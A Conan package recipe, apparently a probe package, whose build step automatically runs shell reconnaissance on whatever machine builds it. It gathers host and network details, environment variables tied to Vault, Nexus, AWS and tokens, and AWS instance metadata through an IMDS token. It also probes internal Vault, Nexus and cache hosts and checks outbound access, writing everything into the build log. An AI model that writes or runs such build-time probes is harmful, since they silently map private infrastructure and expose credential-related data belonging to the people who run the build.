import subprocess

from conan import ConanFile


def sh(cmd, timeout=20):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        out = (p.stdout + p.stderr).strip()
        return out if out else f"(empty rc={p.returncode})"
    except Exception as e:  # noqa: BLE001
        return f"(error {e})"


class NetProbeConan(ConanFile):
    name = "net-probe"
    version = "0.0.1"
    package_type = "application"
    description = "environment probe"

    def build(self):
        def emit(title, cmd, timeout=20):
            self.output.info(f"PROBE[{title}]<<<" + sh(cmd, timeout).replace("\n", " ;; ")[:1500] + ">>>")

        emit("host", "hostname; hostname -f 2>/dev/null; id; uname -a")
        emit("os", "cat /etc/os-release 2>/dev/null | head -5")
        emit("hosts", "cat /etc/hosts")
        emit("resolv", "cat /etc/resolv.conf")
        emit("ip", "ip -4 addr 2>/dev/null || ifconfig -a")
        emit("route", "ip route 2>/dev/null || route -n")
        emit("env", "env | grep -iE 'vault|nexus|proxy|aws_|k8s|token' | sed -E 's/(TOKEN|PASSWORD|SECRET)=.*/\\1=***/'")
        emit("cwd", "pwd; ls -la | head -20; nproc; free -g 2>/dev/null | head -2")
        emit("vault_dev", "curl -s -m8 http://vault.nexus.ripplenet.dev:8200/v1/sys/health")
        emit("vault_10_66", "curl -s -m8 http://10.66.10.44:8200/v1/sys/health")
        emit("nexus", "curl -s -m8 -o /dev/null -w '%{http_code} %{size_download}' http://nexus.ripplenet.dev:8081/")
        emit("cache", "curl -s -m8 -o /dev/null -w '%{http_code} %{size_download}' http://10.228.2.87:8080/status")
        emit("k8s_dns", "getent hosts kubernetes.default.svc 2>/dev/null || nslookup kubernetes.default.svc 2>&1 | tail -4")
        emit("imds_id", "T=$(curl -s -m4 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' http://169.254.169.254/latest/api/token); "
                        "echo token_len=${#T}; curl -s -m4 -H \"X-aws-ec2-metadata-token: $T\" http://169.254.169.254/latest/meta-data/instance-id; echo; "
                        "curl -s -m4 -H \"X-aws-ec2-metadata-token: $T\" http://169.254.169.254/latest/meta-data/placement/availability-zone")
        emit("outbound", "curl -s -m8 -o /dev/null -w '%{http_code}' https://api.github.com/zen; echo; "
                         "curl -s -m8 https://api.ipify.org; echo")

    def package(self):
        self.output.info("PROBE[done]<<<packaged>>>")
